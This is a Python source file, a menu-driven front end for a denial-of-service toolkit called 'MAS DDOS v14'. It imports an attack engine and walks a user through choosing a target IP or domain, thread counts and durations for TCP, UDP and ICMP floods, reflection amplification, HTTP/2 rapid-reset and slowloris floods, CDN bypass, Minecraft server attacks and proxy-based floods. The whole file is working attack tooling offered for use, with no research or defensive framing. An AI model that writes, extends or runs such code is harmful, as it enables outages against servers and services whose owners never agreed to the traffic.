#!/usr/bin/env python3
"""
MAS DDOS v14 — TERMINAL MENU WRAPPER
imports the real engine from mas_ddos_v14.py
both files must be in the same folder
"""

import os, sys, signal, threading, time, socket

# ── import the real engine ────────────────────────────────────────────────────
_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, _HERE)

try:
    import mas_ddos_v14 as _eng
except ImportError:
    print("\033[0;31m[✘] mas_ddos_v14.py not found in same folder as mas_menu.py\033[0m")
    print(f"    expected: {_HERE}/mas_ddos_v14.py")
    sys.exit(1)

# pull what we need directly from the engine
run_mp_session         = _eng.run_mp_session
run_thr_session        = _eng.run_thr_session
run_bypass_domain_session = _eng.run_bypass_domain_session
run_proxy_flood        = _eng.run_proxy_flood
PROXY_MGR              = _eng.PROXY_MGR
_MODE_DESC             = _eng._MODE_DESC
_TCP_MODES             = _eng._TCP_MODES
_UDP_MODES             = _eng._UDP_MODES
_ICMP_MODES            = _eng._ICMP_MODES
_AMP_MODES             = _eng._AMP_MODES
_L7_MODES              = _eng._L7_MODES
_MC_MODES              = _eng._MC_MODES
_COMBO_MODES           = _eng._COMBO_MODES

try:
    import psutil; _PSUTIL = True
except ImportError:
    _PSUTIL = False

# ── ansi ──────────────────────────────────────────────────────────────────────
R="\033[0m"; OR="\033[38;5;208m"; RD="\033[38;5;196m"; GR="\033[38;5;46m"
CY="\033[38;5;51m"; BL="\033[38;5;27m"; PU="\033[38;5;165m"; YL="\033[38;5;226m"
WH="\033[1;37m"; DG="\033[38;5;240m"; BD="\033[1m"; PK="\033[38;5;198m"
AM="\033[38;5;214m"; MC="\033[38;5;82m"

def clr(): os.system("clear")

def banner():
    clr()
    print(f"""{OR}{BD}
  ███╗   ███╗ █████╗ ███████╗
  ████╗ ████║██╔══██╗██╔════╝
  ██╔████╔██║███████║███████╗
  ██║╚██╔╝██║██╔══██║╚════██║
  ██║ ╚═╝ ██║██║  ██║███████║
  ╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝{R}
{DG}  ══════════════════════════════════════════════════════{R}
{WH}        DDOS v14  |  50+ VECTORS  |  TERMINAL MENU{R}
{DG}  ══════════════════════════════════════════════════════{R}
""")

def section(title, color=OR):
    print(f"\n{color}{BD}  ── {title} ──{R}")

def opt(num, label, desc="", color=WH):
    print(f"  {OR}[{num:>2}]{R}  {color}{BD}{label}{R}{f'  {DG}— {desc}{R}' if desc else ''}")

def ask(prompt, default=None):
    suf = f" [{DG}{default}{R}]" if default is not None else ""
    try:
        v = input(f"\n{OR}  ➤ {WH}{prompt}{suf}: {R}").strip()
        return v if v else (str(default) if default is not None else "")
    except (KeyboardInterrupt, EOFError):
        print(); return str(default) if default is not None else ""

def ask_int(prompt, default):
    try: return int(ask(prompt, default))
    except ValueError: return default

def pause():
    try: input(f"\n{DG}  press enter to continue...{R}")
    except (KeyboardInterrupt, EOFError): pass

def warn(msg): print(f"\n  {RD}[!]{R} {msg}")
def ok(msg):   print(f"\n  {GR}[✔]{R} {msg}")
def info(msg): print(f"\n  {CY}[*]{R} {msg}")

# ── shared attack runner ──────────────────────────────────────────────────────
_running = [False]

def _make_callbacks():
    done_ev = threading.Event()
    pps_buf = [0]; bps_buf = [0]; thr_buf = [0]

    def on_tick(elapsed, pps, bps, threads, drop, lmin, lmax, lavg):
        pps_buf[0]=pps; bps_buf[0]=bps; thr_buf[0]=threads
        mbps = bps/1_000_000
        sys.stdout.write(
            f"\r  {DG}[{elapsed:>5.0f}s]{R}"
            f"  {CY}pps:{WH}{pps:>8,}{R}"
            f"  {GR}Mbps:{WH}{mbps:>7.2f}{R}"
            f"  {YL}threads:{WH}{threads:>5}{R}"
            f"  {RD}drop:{WH}{drop:>6}{R}"
        )
        sys.stdout.flush()

    def on_done():
        print(); ok("attack finished"); done_ev.set()

    def on_crash(e):
        print(); warn(f"crash: {e}"); done_ev.set()

    return on_tick, on_done, on_crash, done_ev

def get_target():
    ip = ask("Target IP or domain")
    if not ip: return None, None
    try:
        resolved = socket.gethostbyname(ip)
        if resolved != ip: ok(f"resolved → {resolved}")
        ip = resolved
    except Exception: pass
    port = ask_int("Port", 80)
    return ip, port

def get_common():
    threads  = ask_int("Threads",  512)
    duration = ask_int("Duration (seconds, 0=infinite)", 60)
    return threads, duration

def get_intensity():
    print(f"\n  {DG}intensity:{R} normal / ultra / ultraplus / max / ultramax / ultramax_plus")
    return ask("Intensity mode", "normal")

# ── MODE PICKER generic ───────────────────────────────────────────────────────
def run_mode(ip, port, mode, threads, duration, intensity="normal", psz=1400):
    info(f"{mode.upper()} → {ip}:{port} | {threads}T | {duration}s | intensity={intensity}")
    on_tick, on_done, on_crash, done_ev = _make_callbacks()
    _running[0] = True
    try:
        run_mp_session(
            dst_ip=ip, port=port, mode=mode,
            n_proc=max(1, os.cpu_count() or 4),
            n_threads=threads, duration=duration,
            psz=psz, rate=0,
            mc_hold=500, mc_conns=200,
            cpu_peg=False, ram_bomb=False, ram_pct=0,
            on_tick=on_tick, on_done=on_done, on_crash=on_crash,
            max_mode=(mode in ("max","max_v10")),
            adaptive=False,
        )
        done_ev.wait(timeout=max(duration+5,10) if duration>0 else 999999)
    except KeyboardInterrupt:
        print(); ok("stopped by user")
    finally:
        _running[0] = False

# ── sub menus ─────────────────────────────────────────────────────────────────

def _mode_menu(title, modes, color):
    while True:
        banner()
        section(title, color)
        for i, m in enumerate(modes, 1):
            desc = _MODE_DESC.get(m, "")
            opt(i, m.upper(), desc, color)
        opt(0, "Back", color=DG)
        c = ask("Select")
        if c == "0" or c == "": return
        try: idx = int(c)-1
        except ValueError: continue
        if idx < 0 or idx >= len(modes): continue
        mode = modes[idx]
        ip, port = get_target()
        if not ip: continue
        thr, dur = get_common()
        intensity = get_intensity()
        run_mode(ip, port, mode, thr, dur, intensity)
        pause()

def menu_tcp():   _mode_menu("TCP ATTACKS",  _TCP_MODES,   RD)
def menu_udp():   _mode_menu("UDP ATTACKS",  _UDP_MODES,   BL)
def menu_icmp():  _mode_menu("ICMP ATTACKS", _ICMP_MODES,  CY)
def menu_amp():   _mode_menu("AMPLIFICATION",_AMP_MODES,   YL)
def menu_l7():    _mode_menu("L7 / HTTP",    _L7_MODES,    PU)
def menu_mc():    _mode_menu("MINECRAFT",    _MC_MODES,    MC)
def menu_combo(): _mode_menu("COMBO MODES",  _COMBO_MODES, AM)

def menu_proxy():
    banner()
    section("PROXY FLOOD", CY)
    pf = ask("Path to proxy.txt", "proxy.txt")
    if not os.path.exists(pf):
        warn(f"file not found: {pf}"); pause(); return
    PROXY_MGR.load(pf)
    proxies = PROXY_MGR.proxies()
    ok(f"loaded {len(proxies)} proxies")
    ip, port = get_target()
    if not ip: return
    thr = ask_int("Threads per proxy", 10)
    dur = ask_int("Duration (seconds, 0=infinite)", 60)
    print(f"\n  {DG}mode:{R} http / tls / slow")
    mode = ask("Flood mode", "http")
    info(f"Proxy Flood → {ip}:{port} | {len(proxies)} proxies × {thr}T | {dur}s | {mode}")
    stop_ev = threading.Event()
    def on_tick(e, pps, bps, t, *a):
        sys.stdout.write(f"\r  [{e:>5.0f}s]  pps:{pps:>8,}  Mbps:{bps/1e6:>7.2f}  threads:{t:>5}")
        sys.stdout.flush()
    def on_done(): print(); ok("done"); stop_ev.set()
    try:
        run_proxy_flood(ip, port, mode, thr, stop_ev, on_tick=on_tick, on_done=on_done)
        if dur > 0: time.sleep(dur); stop_ev.set()
        else:
            while not stop_ev.is_set(): time.sleep(1)
    except KeyboardInterrupt:
        stop_ev.set(); print(); ok("stopped")
    pause()

def menu_bypass():
    banner()
    section("DOMAIN BYPASS FLOOD", PK)
    domain = ask("Domain (e.g. example.com)")
    if not domain: return
    port = ask_int("Port", 443)
    thr  = ask_int("Threads per vector", 50)
    dur  = ask_int("Duration (seconds, 0=infinite)", 60)
    print(f"\n  {DG}vectors (comma separated or 'all'):{R}")
    print(f"  http_flood, tls_flood, h2_rapid_reset, tls_reneg, http_pipeline, slowloris, rudy, quic_flood")
    vec_in = ask("Vectors", "all")
    all_vecs = ["http_flood","tls_flood","h2_rapid_reset","tls_reneg","http_pipeline","slowloris","rudy","quic_flood"]
    vectors = all_vecs if vec_in.strip().lower() == "all" else [v.strip() for v in vec_in.split(",")]
    info(f"Bypass → {domain}:{port} | {len(vectors)} vectors | {thr}T/vec | {dur}s")
    stop_ev = threading.Event()
    def on_tick(elapsed, alive):
        sys.stdout.write(f"\r  [{elapsed:>5.0f}s]  threads alive:{alive:>5}"); sys.stdout.flush()
    def on_done(): print(); ok("done")
    try:
        t = threading.Thread(
            target=run_bypass_domain_session,
            args=(domain, port, vectors, thr, stop_ev),
            kwargs={"on_tick": on_tick, "on_done": on_done, "resolve_interval": 30.0},
            daemon=True
        )
        t.start()
        if dur > 0: time.sleep(dur); stop_ev.set()
        else:
            while not stop_ev.is_set(): time.sleep(1)
    except KeyboardInterrupt:
        stop_ev.set(); print(); ok("stopped")
    pause()

def menu_settings():
    banner()
    section("SETTINGS / INFO", DG)
    print(f"\n  python  : {sys.version.split()[0]}")
    print(f"  engine  : {_HERE}/mas_ddos_v14.py")
    print(f"  psutil  : {'yes' if _PSUTIL else 'no'}")
    if _PSUTIL:
        print(f"  cpu     : {psutil.cpu_percent(1):.0f}%")
        print(f"  ram     : {psutil.virtual_memory().percent:.0f}%")
        print(f"  cores   : {psutil.cpu_count()}")
    print(f"  root    : {'yes' if os.geteuid()==0 else 'no  (SYN/ICMP/spoof/amp need root)'}")
    print(f"\n  {DG}notes:{R}")
    print(f"  {DG}• run as root: sudo mas  (unlocks raw socket vectors){R}")
    print(f"  {DG}• proxy.txt: one proxy per line, ip:port{R}")
    print(f"  {DG}• Ctrl+C stops any running attack{R}")
    print(f"  {DG}• mas --update  pulls latest files from github{R}")
    pause()

# ── main menu ─────────────────────────────────────────────────────────────────
def main():
    signal.signal(signal.SIGINT, lambda s, f: None)
    while True:
        banner()

        section("LAYER 3/4 — NETWORK", RD)
        opt(1,  "TCP",         f"{len(_TCP_MODES)} vectors — SYN/ACK/RST/FIN/XMAS/NULL/ECN...", RD)
        opt(2,  "UDP",         f"{len(_UDP_MODES)} vectors — flood/max/spoof/QUIC/DNS/NTP...", BL)
        opt(3,  "ICMP",        f"{len(_ICMP_MODES)} vectors — echo/oversized/redirect", CY)
        opt(4,  "AMPLIFICATION",f"{len(_AMP_MODES)} vectors — DNS/NTP/Memcache/SSDP/SNMP/CLDAP/CharGen", YL)

        section("LAYER 7 — APPLICATION", PU)
        opt(5,  "HTTP / L7",   f"{len(_L7_MODES)} vectors — slow/RUDY/HTTP/TLS/H2/WS", PU)
        opt(6,  "Domain Bypass","CDN bypass — multi-IP, 8 L7 vectors, real SNI", PK)

        section("MINECRAFT", MC)
        opt(7,  "Minecraft",   f"{len(_MC_MODES)} vectors — ping/join/drain/legacy/blitz", MC)

        section("COMBO ATTACKS", AM)
        opt(8,  "Combo Modes", f"{len(_COMBO_MODES)} combos — blitz/ampall/max/max_v10/aws_crush...", AM)

        section("ADVANCED", CY)
        opt(9,  "Proxy Flood", "fire through proxy.txt fleet", CY)

        section("SYSTEM", DG)
        opt(10, "Settings / Info", "", DG)
        opt(0,  "Exit", color=DG)

        print()
        c = ask("Select option")

        {
            "1":  menu_tcp,
            "2":  menu_udp,
            "3":  menu_icmp,
            "4":  menu_amp,
            "5":  menu_l7,
            "6":  menu_bypass,
            "7":  menu_mc,
            "8":  menu_combo,
            "9":  menu_proxy,
            "10": menu_settings,
            "0":  sys.exit,
        }.get(c, lambda: None)()

if __name__ == "__main__":
    multiprocessing = __import__("multiprocessing")
    multiprocessing.freeze_support()
    main()
